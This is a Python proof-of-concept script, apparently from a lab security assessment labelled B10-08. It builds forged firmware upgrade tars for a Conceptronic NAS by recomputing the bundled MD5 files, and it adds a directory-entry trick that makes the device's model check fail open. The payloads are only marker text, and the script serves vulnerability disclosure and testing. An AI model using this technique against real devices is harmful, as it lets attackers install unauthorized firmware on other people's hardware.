#!/usr/bin/env python3
"""Build the B10-08 PoC upload packages from the vendor upgrade tar (Python stdlib only).

usage: forge.py <vendor CH3HNAS-Funplug.2.4.11.bin> <out dir> [--other-bootfs <gzip'd ext2 with another /etc/model>]

Packages keep the vendor member order, modes and mtimes. Nothing is signed: the only gate in setup.cgi is
`md5sum <image>` == first field of the `<image>.md5sum` file that travels in the same tar.
The images are deliberately small because the emulated device accepts uploads at only ~10 KB/s.
"""
import gzip
import hashlib
import io
import sys
import tarfile
from pathlib import Path

src, out = Path(sys.argv[1]), Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)
other = Path(sys.argv[sys.argv.index('--other-bootfs') + 1]) if '--other-bootfs' in sys.argv else None

KERNEL_NOTE = (b"\n\n=== B10-08 LAB: FORGED KERNEL IMAGE ===\n"
               b"Attacker-controlled content appended to the first 16 KiB of the vendor uImage.bin.\n"
               b"No Conceptronic release contains this file. The updater accepts it because uImage.md5sum\n"
               b"in the same tar was recomputed by the attacker.\n").ljust(1024, b" ")
FS_NOTE = (b"=== B10-08 LAB: FORGED FILESYSTEM IMAGE ===\n"
           b"This is plain text, not a SquashFS. No signature, header or structure is checked anywhere;\n"
           b"only the MD5 in filesystem.bin.md5sum (same tar) has to match.\n").ljust(2048, b" ")

with tarfile.open(src) as t:
    members = t.getmembers()
    info = {m.name: m for m in members}
    data = {m.name: t.extractfile(m).read() for m in members}
order = [m.name for m in members]


def md5(b):
    return hashlib.md5(b).hexdigest()


def md5file(image, digest):
    return f"{digest}  {image}\n".encode()


def write(name, files, dirs=()):
    with tarfile.open(out / name, "w", format=tarfile.GNU_FORMAT) as t:
        for fn, blob in files:
            ti = info[fn]
            ti.size = len(blob)
            t.addfile(ti, io.BytesIO(blob))
        for dn in dirs:
            ti = tarfile.TarInfo(dn)
            ti.type = tarfile.DIRTYPE
            ti.mode = 0o755
            ti.mtime = info["uImage.bin"].mtime
            t.addfile(ti)


forged_kernel = data["uImage.bin"][:16384] + KERNEL_NOTE
forged_fs = FS_NOTE
forged = dict(data)
forged["uImage.bin"] = forged_kernel
forged["uImage.md5sum"] = md5file("uImage.bin", md5(forged_kernel))
forged["filesystem.bin"] = forged_fs
forged["filesystem.bin.md5sum"] = md5file("filesystem.bin", md5(forged_fs))
kernel_only = ["uImage.bin", "uImage.md5sum", "bootfs.bin", "bootfs.bin.md5sum", "project.txt"]

packages = {
    # forged kernel + forged filesystem, vendor bootfs (model check answers "success")
    "forged.tar": {**forged, "_members": order},
    # the same forged kernel with the vendor's original uImage.md5sum left in place -> MD5 mismatch
    "tampered.tar": {**forged, "uImage.md5sum": data["uImage.md5sum"], "_members": order},
}
if other:
    other_bootfs = other.read_bytes()
    packages.update({
        # forged kernel + bootfs of another model: the vendor model comparison answers "fail"
        "othermodel.tar": {**forged, "bootfs.bin": other_bootfs,
                           "bootfs.bin.md5sum": md5file("bootfs.bin", md5(other_bootfs)), "_members": kernel_only},
        # same, plus a directory entry named "model": the verdict file cannot be written or read -> fail-open
        "bypass.tar": {**forged, "bootfs.bin": other_bootfs,
                       "bootfs.bin.md5sum": md5file("bootfs.bin", md5(other_bootfs)), "_members": kernel_only},
    })
manifest = [f"vendor tar: {src.name}",
            f"vendor uImage.bin        md5 {md5(data['uImage.bin'])}  {len(data['uImage.bin'])} bytes",
            f"forged uImage.bin        md5 {md5(forged_kernel)}  {len(forged_kernel)} bytes (16 KiB of the vendor image + 1 KiB marker)",
            f"forged filesystem.bin    md5 {md5(forged_fs)}  {len(forged_fs)} bytes (text)"]
for name, p in packages.items():
    dirs = ["model"] if name == "bypass.tar" else []
    write(name, [(n, p[n]) for n in p["_members"]], dirs)
    manifest.append(f"{name:15s} {(out / name).stat().st_size:7d} bytes  members: "
                    + ", ".join(f"{n}({md5(p[n])[:8]})" for n in p["_members"]) + (f" model/(dir)" if dirs else ""))
(out / "manifest.txt").write_text("\n".join(manifest) + "\n")
print("\n".join(manifest))
